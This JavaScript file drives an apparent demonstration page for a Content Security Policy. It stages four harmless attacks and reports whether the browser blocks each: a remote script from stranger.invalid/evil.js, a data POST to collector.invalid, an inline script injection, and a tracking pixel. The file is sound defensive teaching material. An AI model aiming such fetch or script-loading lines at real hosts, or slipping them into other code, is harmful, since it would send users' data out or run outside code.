// Real, harmless attempts to break the rules in _headers. The browser blocks them and reports back.
// The .invalid addresses can never belong to a real server.
// Browsers may keep files for hours. After changing a script or style, raise ?v= everywhere it appears,
// so that nobody gets an old file together with a new one.
import { launch } from './scene.js?v=3';

const attacks = {
  stranger: {
    name: "Load a stranger's script",
    why: 'Scripts may only come from sources I approved.',
    throwIt: () => launch('crate'),
    attempt() {
      const script = document.createElement('script');
      script.src = 'https://stranger.invalid/evil.js';
      document.head.append(script);
      script.remove();
    },
  },
  send: {
    name: 'Send data to a stranger',
    why: 'The page may not talk to servers I did not approve.',
    throwIt: () => launch('bottle'),
    attempt() {
      fetch('https://collector.invalid/', { method: 'POST', body: 'hello' }).catch(() => {});
    },
  },
  inject: {
    name: 'Inject some code',
    why: 'Code written straight into the page never runs.',
    throwIt: () => launch('coconut'),
    attempt() {
      const script = document.createElement('script');
      script.textContent = 'window.escaped = true';
      document.head.append(script);
      script.remove();
    },
  },
  pixel: {
    name: 'Plant a spy pixel',
    why: 'Images may only come from this site.',
    throwIt: () => launch('gull'),
    attempt() {
      new Image().src = 'https://spy.invalid/pixel.gif';
    },
  },
};

const log = document.getElementById('log');
const waiting = new Map();

function report(id, result) {
  document.getElementById('empty')?.remove();
  const row = document.createElement('li');
  for (const [tag, text] of [['b', attacks[id].name], ['span', attacks[id].why], ['code', result]]) {
    const part = document.createElement(tag);
    part.textContent = text;
    row.append(part);
  }
  log.prepend(row);
  while (log.children.length > 6) log.lastElementChild.remove();
  // Show the newest entry, even if someone has scrolled down.
  log.scrollTo({ top: 0, behavior: matchMedia('(prefers-reduced-motion: reduce)').matches ? 'auto' : 'smooth' });
}

function attackBehind({ effectiveDirective, blockedURI }) {
  if (effectiveDirective === 'connect-src') return 'send';
  if (effectiveDirective === 'img-src') return 'pixel';
  if (effectiveDirective.startsWith('script-src')) return blockedURI === 'inline' ? 'inject' : 'stranger';
}

document.addEventListener('securitypolicyviolation', event => {
  const id = attackBehind(event);
  if (!waiting.has(id)) return;
  clearTimeout(waiting.get(id));
  waiting.delete(id);
  report(id, `Blocked by ${event.effectiveDirective}: ${event.blockedURI}`);
});

for (const [id, attack] of Object.entries(attacks)) {
  document.getElementById(id).addEventListener('click', () => {
    if (waiting.has(id)) return;
    attack.throwIt();
    waiting.set(id, setTimeout(() => {
      waiting.delete(id);
      report(id, id === 'inject' && window.escaped ? 'It got through!' : 'The browser reported no block');
    }, 1500));
    attack.attempt();
  });
}
